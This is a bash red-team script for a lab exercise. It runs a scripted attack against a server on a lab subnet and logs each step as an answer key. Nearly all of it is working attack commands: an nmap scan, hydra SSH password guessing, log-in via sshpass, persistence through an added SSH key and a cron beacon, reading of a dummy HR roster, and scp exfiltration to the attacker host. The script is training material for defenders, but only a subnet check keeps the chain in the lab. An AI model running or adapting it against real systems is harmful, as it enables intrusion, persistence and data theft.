#!/usr/bin/env bash
# Lab 05-09: red-team script for ATT01. Runs ONLY against the lab subnet 172.20.99.0/24.
# Steps: service scan, SSH password guessing with a 5-word list, log-in, persistence (SSH key + cron),
# read of dummy HR data and copy-out. Writes its own timeline to scenario-steps.log (the answer key).
set -euo pipefail
TARGET=${1:?usage: run-scenario.sh <srv01-ip> <wordlist>}
LIST=${2:?usage: run-scenario.sh <srv01-ip> <wordlist>}
case "$TARGET" in 172.20.99.*) ;; *) echo "refusing: $TARGET is not in the lab subnet"; exit 1 ;; esac
LOG=scenario-steps.log
step() { printf '%s %s\n' "$(date -u +%Y-%m-%dT%H:%M:%SZ)" "$1" | tee -a "$LOG"; }

step "E1 recon: nmap -sV -p 22,80 $TARGET"
nmap -sV -p 22,80 "$TARGET" > step1-nmap.txt
step "E2 credential access: hydra ssh password guessing for user intern"
hydra -l intern -P "$LIST" -t 2 -f "ssh://$TARGET" > step2-hydra.txt || true
PW=$(awk '/login: intern/ {for (i=1;i<=NF;i++) if ($i=="password:") print $(i+1)}' step2-hydra.txt)
[ -n "$PW" ] || { step "stop: password not found"; exit 1; }
[ -f lab_ed25519 ] || ssh-keygen -q -t ed25519 -N "" -f lab_ed25519
step "E3 initial access + persistence: log in, add SSH key and cron beacon"
SSHPASS="$PW" sshpass -e ssh -o StrictHostKeyChecking=no "intern@$TARGET" \
  "mkdir -p ~/.ssh && echo '$(cat lab_ed25519.pub)' >> ~/.ssh/authorized_keys && \
   (crontab -l 2>/dev/null; echo '*/5 * * * * date >> /tmp/.lab-beacon') | crontab -"
step "E4 discovery and collection: read /srv/hr/dummy-roster.csv"
ssh -i lab_ed25519 -o StrictHostKeyChecking=no "intern@$TARGET" "id; sudo -n -l 2>&1 | head -3; cat /srv/hr/dummy-roster.csv" > step4-collect.txt
step "E5 exfiltration: copy roster to ATT01 over SSH"
scp -i lab_ed25519 -o StrictHostKeyChecking=no "intern@$TARGET:/srv/hr/dummy-roster.csv" ./exfil-roster.csv
step "done"
